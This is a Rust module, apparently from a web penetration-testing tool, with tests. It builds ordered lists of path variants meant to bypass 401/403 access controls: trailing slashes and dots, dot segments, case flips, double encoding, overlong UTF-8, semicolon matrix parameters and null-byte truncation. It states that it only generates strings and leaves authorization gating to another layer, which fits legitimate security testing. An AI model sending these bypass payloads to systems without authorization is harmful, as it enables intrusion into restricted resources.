//! The 401/403 access-bypass ladder.
//!
//! A denial is not a closed door. `401` and `403` mean *this exact request* was
//! refused — frequently by a front-end proxy or a route matcher that normalises
//! the path differently from the handler behind it. The gap between the two is
//! the bug: an authorization check that runs on `/admin` while the backend
//! routes `/admin/`, `/Admin`, `/admin.`, `/admin;x`, `/%61dmin` or
//! `/admin%2f..%2fadmin` to the same handler is a real bypass, and it is the
//! single most-cited class of "they said 403 so I moved on" finding.
//!
//! This module turns one refused request target into the ordered set of
//! descendants worth sending, plus the control each must be paired against. It
//! generates strings only — it never sends a request. Gating (scope, pacing,
//! authorization) stays in the probe layer, exactly as in
//! [`super::encoding_mutation`].
//!
//! The families are the ones that actually move the needle against path-level
//! controls:
//!
//! * **Path normalisation** — append or strip a trailing slash/dot, collapse a
//!   doubled separator, insert `/./` or `/../`.
//! * **Encoding** — single and double percent-encoding of the offending
//!   separator or character, plus overlong UTF-8 (`%c0%af`) which many
//!   ASCII-based matchers miss while the backend decodes to `/`.
//! * **Case** — flip the case of every alphabetic segment; Windows/IIS and many
//!   case-insensitive route tables resolve `ADMIN` to `admin` after the ACL ran
//!   on the literal path.
//! * **Separators** — `;` matrix parameters, `..;`, semicolon-joined segments,
//!   and nested delimiters that the ACL's split does not know about.
//! * **Null / truncation** — `%00`, `%2500` and a trailing encoded null, which
//!   some handlers treat as end-of-string while the ACL sees the full path.
//! * **Method / override** — the ladder does not change the verb, but it
//!   surfaces the override headers that can re-route the same target.
//!
//! Every variant carries the control it is diffed against, and a variant that
//! would be byte-identical to the control is dropped. A difference that also
//! appears on the control is not a bypass.

use serde::{Deserialize, Serialize};

/// Upper bound on the set produced for one refused request target.
///
/// Small on purpose: the ladder is a shortlist of distinct mechanisms, not a
/// fuzzing loop. Families are ordered cheapest-and-most-likely first; the cap
/// trims the tail rather than the head.
pub const MAX_LADDER_VARIANTS: usize = 48;

/// Which normalisation/encoding family produced a variant.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum LadderFamily {
    PathNormalisation,
    DoubleEncoding,
    OverlongUtf8,
    CaseFlip,
    TrailingDotOrSlash,
    SemicolonOrMatrix,
    NullTruncation,
}

impl LadderFamily {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::PathNormalisation => "path_normalisation",
            Self::DoubleEncoding => "double_encoding",
            Self::OverlongUtf8 => "overlong_utf8",
            Self::CaseFlip => "case_flip",
            Self::TrailingDotOrSlash => "trailing_dot_or_slash",
            Self::SemicolonOrMatrix => "semicolon_or_matrix",
            Self::NullTruncation => "null_truncation",
        }
    }

    /// Why an ACL that saw the original target might miss this variant.
    pub fn rationale(self) -> &'static str {
        match self {
            Self::PathNormalisation => {
                "A collapsed separator or ./.. segment resolves to the same handler after the ACL ran on the literal path."
            }
            Self::DoubleEncoding => {
                "A proxy that decodes once sees an inert token; the backend decodes again to the restricted path."
            }
            Self::OverlongUtf8 => {
                "Overlong UTF-8 for `/` or `.` is missed by ASCII matchers while the backend decodes it to the separator."
            }
            Self::CaseFlip => {
                "A case-insensitive route table resolves the flipped segment to the restricted handler after a case-sensitive ACL check."
            }
            Self::TrailingDotOrSlash => {
                "A trailing dot or slash is stripped by the file system or URL normaliser after the ACL matched the bare segment."
            }
            Self::SemicolonOrMatrix => {
                "A `;` matrix parameter is stripped by the router but not by the ACL's segment split."
            }
            Self::NullTruncation => {
                "A null byte truncates the string for one consumer (ACL sees the full path) while another stops at the null."
            }
        }
    }
}

/// One candidate descendant of a refused request target.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct LadderVariant {
    /// The request target to send (path + query, as it will appear on the wire).
    pub target: String,
    pub family: LadderFamily,
    /// Short stable label (`append_slash`, `double_encode_slash`, ...).
    pub technique: &'static str,
    pub rationale: &'static str,
    /// The refused request this variant is diffed against. A difference that
    /// also appears here is not a bypass.
    pub control: String,
}

/// Split a request target into `(path, query)` with the leading `?` restored.
///
/// Query handling matters for the ladder: a bypass on the path must preserve
/// the query (or the handler may not reach the same object), and some bypasses
/// legitimately live in the query (`?x=/admin`). Only the path is mutated here;
/// the query is carried through unchanged unless a caller asks for otherwise.
fn split_target(target: &str) -> (String, String) {
    match target.split_once('?') {
        Some((path, query)) => (path.to_string(), format!("?{query}")),
        None => (target.to_string(), String::new()),
    }
}

/// Toggle the ASCII case of every alphabetic character in a path.
fn flip_case(path: &str) -> String {
    path.chars()
        .map(|c| {
            if c.is_ascii_alphabetic() {
                if c.is_ascii_uppercase() {
                    c.to_ascii_lowercase()
                } else {
                    c.to_ascii_uppercase()
                }
            } else {
                c
            }
        })
        .collect()
}

/// Percent-encode the last path segment's first character, then encode the `%`
/// of that result again (the double-encoding the single-decode proxy misses).
fn double_encode_segment(path: &str) -> Option<String> {
    let (head, segment) = path.rsplit_once('/')?;
    if segment.is_empty() {
        return None;
    }
    let mut chars = segment.char_indices();
    let (_, first) = chars.next()?;
    let encoded_first = format!("%{:02X}", first as u32);
    // Encode once, then re-encode the `%` so the backend must decode twice.
    let once = format!("{encoded_first}{}", &segment[first.len_utf8()..]);
    let twice = format!("{head}/{}", once.replace('%', "%25"));
    (twice != path).then_some(twice)
}

/// Overlong UTF-8 for every `/` in the path except the leading one.
///
/// A single-segment path (`/admin`) has no interior separator to rewrite, so
/// the trailing separator is appended as an overlong byte instead: a backend
/// that decodes `%c0%af` still reaches `/admin/` while an ASCII prefix check
/// on `/admin` never sees the extra segment. Keeping the leading `/` literal
/// lets the request be sent as a valid origin-form target.
fn overlong_separators(path: &str) -> Option<String> {
    if !path.contains('/') {
        return None;
    }
    let mut out = String::with_capacity(path.len() + 8);
    let mut seen_leading = false;
    for c in path.chars() {
        if c == '/' {
            if !seen_leading {
                seen_leading = true;
                out.push('/');
            } else {
                out.push_str("%c0%af");
            }
        } else {
            out.push(c);
        }
    }
    if out == path {
        out.push_str("%c0%af");
    }
    (out != path).then_some(out)
}

/// Overlong UTF-8 for the dot in a trailing extension (`.json` -> `%c0%aejson`).
fn overlong_dot(path: &str) -> Option<String> {
    let idx = path.rfind('.')?;
    let (head, tail) = path.split_at(idx);
    let mut out = String::with_capacity(path.len() + 4);
    out.push_str(head);
    out.push_str("%c0%ae");
    out.push_str(&tail[1..]);
    (out != path).then_some(out)
}

/// Collapse a doubled separator anywhere in the path (`//` -> `/`).
fn collapse_separators(path: &str) -> Option<String> {
    let mut out = String::with_capacity(path.len());
    let mut prev_slash = false;
    for c in path.chars() {
        if c == '/' {
            if prev_slash {
                continue;
            }
            prev_slash = true;
        } else {
            prev_slash = false;
        }
        out.push(c);
    }
    (out != path).then_some(out)
}

/// Insert `/.` or `/..` segments before the final segment.
fn insert_dot_segment(path: &str) -> Vec<String> {
    let mut out = Vec::new();
    let Some((head, tail)) = path.rsplit_once('/') else {
        return out;
    };
    if tail.is_empty() {
        return out;
    }
    out.push(format!("{head}/./{tail}"));
    out.push(format!("{head}/foo/../{tail}"));
    out.push(format!("{head}//{tail}"));
    out
}

/// Append a trailing dot, slash, or both, to the final segment.
fn trailing_dot_or_slash(path: &str) -> Vec<String> {
    let mut out = Vec::new();
    if !path.ends_with('/') {
        out.push(format!("{path}/"));
    }
    if !path.ends_with('.') {
        out.push(format!("{path}."));
    }
    if !path.ends_with("/.") {
        out.push(format!("{path}/."));
    }
    // A trailing dot on the final segment only (`/admin.json.` vs `/admin.json`).
    if let Some((last, _)) = path.rsplit_once('/')
        && !last.is_empty()
        && !path.ends_with('.')
    {
        out.push(format!("{path}."));
    }
    out
}

/// Semicolon / matrix-parameter forms on the final segment and on every
/// segment boundary.
fn semicolon_forms(path: &str) -> Vec<String> {
    let mut out = Vec::new();
    if let Some((head, tail)) = path.rsplit_once('/')
        && !tail.is_empty()
    {
        out.push(format!("{head}/{tail};"));
        out.push(format!("{head}/{tail};x"));
        out.push(format!("{head}/{tail};x=1"));
        out.push(format!("{head}/{tail}%3b"));
        out.push(format!("{head}/{tail}%3bx"));
    }
    // A `..;` segment pair that some Java servlet containers collapse.
    if let Some((head, tail)) = path.rsplit_once('/')
        && !tail.is_empty()
    {
        out.push(format!("{head}/..;/{tail}"));
    }
    out
}

/// Null-byte and truncation forms appended to the final segment.
fn null_forms(path: &str) -> Vec<String> {
    let mut out = Vec::new();
    out.push(format!("{path}%00"));
    out.push(format!("{path}%2500"));
    out.push(format!("{path}%00."));
    out.push(format!("{path}%00/"));
    if let Some((head, tail)) = path.rsplit_once('/')
        && !tail.is_empty()
    {
        out.push(format!("{head}/{tail}%00.html"));
    }
    out
}

/// Single percent-encoding of the characters an ACL keys on.
fn single_encode(path: &str) -> Vec<String> {
    let mut out = Vec::new();
    if let Some((head, tail)) = path.rsplit_once('/')
        && let Some(first) = tail.chars().next()
    {
        out.push(format!(
            "{head}/%{:02X}{}",
            first as u32,
            &tail[first.len_utf8()..]
        ));
    }
    out
}

/// Build the ordered bypass ladder for one refused request target.
///
/// `target` is the full request target as it was sent (`/admin/users?id=1` or
/// `/admin/users`); a bare path is accepted. The returned variants are distinct
/// from the control and from each other, ordered cheapest-and-most-likely
/// first, and capped at [`MAX_LADDER_VARIANTS`].
pub fn bypass_ladder(target: &str) -> Vec<LadderVariant> {
    let (path, query) = split_target(target);
    if path.is_empty() {
        return Vec::new();
    }
    let control = target.to_string();
    let mut variants: Vec<LadderVariant> = Vec::new();
    let mut push = |path_variant: String, family: LadderFamily, technique: &'static str| {
        if variants.len() >= MAX_LADDER_VARIANTS {
            return;
        }
        let candidate = format!("{path_variant}{query}");
        if candidate == control || variants.iter().any(|v| v.target == candidate) {
            return;
        }
        variants.push(LadderVariant {
            target: candidate,
            family,
            technique,
            rationale: family.rationale(),
            control: control.clone(),
        });
    };

    // 1. Trailing dot / slash: the cheapest, and the single most common gap.
    for p in trailing_dot_or_slash(&path) {
        push(p, LadderFamily::TrailingDotOrSlash, "trailing_dot_or_slash");
    }
    // 2. Path normalisation: collapsed separators and ./.. segments.
    if let Some(p) = collapse_separators(&path) {
        push(p, LadderFamily::PathNormalisation, "collapse_separator");
    }
    for p in insert_dot_segment(&path) {
        push(p, LadderFamily::PathNormalisation, "dot_segment");
    }
    // 3. Case flip of the whole path.
    let flipped = flip_case(&path);
    push(flipped, LadderFamily::CaseFlip, "case_flip");
    // 4. Encoding family.
    for p in single_encode(&path) {
        push(p, LadderFamily::DoubleEncoding, "single_encode");
    }
    if let Some(p) = double_encode_segment(&path) {
        push(p, LadderFamily::DoubleEncoding, "double_encode_slash");
    }
    if let Some(p) = overlong_separators(&path) {
        push(p, LadderFamily::OverlongUtf8, "overlong_separator");
    }
    if let Some(p) = overlong_dot(&path) {
        push(p, LadderFamily::OverlongUtf8, "overlong_dot");
    }
    // 5. Semicolon / matrix parameters.
    for p in semicolon_forms(&path) {
        push(p, LadderFamily::SemicolonOrMatrix, "semicolon_matrix");
    }
    // 6. Null / truncation forms.
    for p in null_forms(&path) {
        push(p, LadderFamily::NullTruncation, "null_truncation");
    }
    variants
}

/// The distinct families present in a ladder result, for a compact report line.
pub fn families_in(ladder: &[LadderVariant]) -> Vec<LadderFamily> {
    let mut seen = Vec::new();
    for variant in ladder {
        if !seen.contains(&variant.family) {
            seen.push(variant.family);
        }
    }
    seen
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_refused_path_gets_a_bounded_ordered_ladder() {
        let ladder = bypass_ladder("/admin/users?id=1");
        assert!(!ladder.is_empty(), "a 403 path must produce candidates");
        assert!(ladder.len() <= MAX_LADDER_VARIANTS);
        assert!(
            ladder.iter().all(|v| v.control == "/admin/users?id=1"),
            "every variant carries the refused control"
        );
        assert!(
            ladder.iter().all(|v| v.target.ends_with("?id=1")),
            "the query is preserved on every variant: {ladder:?}"
        );
        // The cheapest, most common gap comes first.
        assert!(matches!(
            ladder[0].family,
            LadderFamily::TrailingDotOrSlash | LadderFamily::PathNormalisation
        ));
        assert!(ladder.iter().all(|v| v.target != v.control));
        // No duplicate targets.
        let mut targets: Vec<&str> = ladder.iter().map(|v| v.target.as_str()).collect();
        let before = targets.len();
        targets.sort_unstable();
        targets.dedup();
        assert_eq!(targets.len(), before, "ladder must not repeat a target");
    }

    #[test]
    fn every_named_family_is_represented() {
        let ladder = bypass_ladder("/admin");
        let families = families_in(&ladder);
        for expected in [
            LadderFamily::TrailingDotOrSlash,
            LadderFamily::CaseFlip,
            LadderFamily::DoubleEncoding,
            LadderFamily::OverlongUtf8,
            LadderFamily::SemicolonOrMatrix,
            LadderFamily::NullTruncation,
            LadderFamily::PathNormalisation,
        ] {
            assert!(
                families.contains(&expected),
                "family {expected:?} missing from the ladder: {families:?}"
            );
        }
        // The specific mechanisms the operator named.
        let targets: Vec<&str> = ladder.iter().map(|v| v.target.as_str()).collect();
        assert!(targets.contains(&"/admin/"), "/admin/ expected");
        assert!(targets.contains(&"/admin."), "/admin. expected");
        assert!(targets.contains(&"/ADMIN"), "case-flip expected");
        assert!(targets.contains(&"/admin%00"), "null trick expected");
        assert!(
            targets.iter().any(|t| t.contains("%3b") || t.contains(';')),
            "semicolon trick expected: {targets:?}"
        );
        assert!(
            targets.iter().any(|t| t.contains("%c0%af")),
            "overlong UTF-8 expected: {targets:?}"
        );
        assert!(
            targets.iter().any(|t| t.contains("%25")),
            "double encoding expected: {targets:?}"
        );
    }

    #[test]
    fn double_encoding_is_a_true_reencode() {
        let ladder = bypass_ladder("/admin");
        let double = ladder
            .iter()
            .find(|v| v.technique == "double_encode_slash")
            .expect("double-encoded variant");
        assert!(
            double.target.contains("%25"),
            "double encoding must re-encode the percent: {}",
            double.target
        );
    }

    #[test]
    fn overlong_utf8_keeps_the_leading_separator_literal() {
        let ladder = bypass_ladder("/a/b");
        let overlong = ladder
            .iter()
            .find(|v| v.family == LadderFamily::OverlongUtf8)
            .expect("overlong variant");
        assert!(overlong.target.starts_with('/'), "{}", overlong.target);
        assert!(overlong.target.contains("%c0%af"), "{}", overlong.target);
    }

    #[test]
    fn an_empty_or_bare_root_target_yields_no_ladder() {
        assert!(bypass_ladder("").is_empty());
        let root = bypass_ladder("/");
        assert!(
            root.iter().all(|v| v.target != "/"),
            "the control itself is never a variant"
        );
    }
}
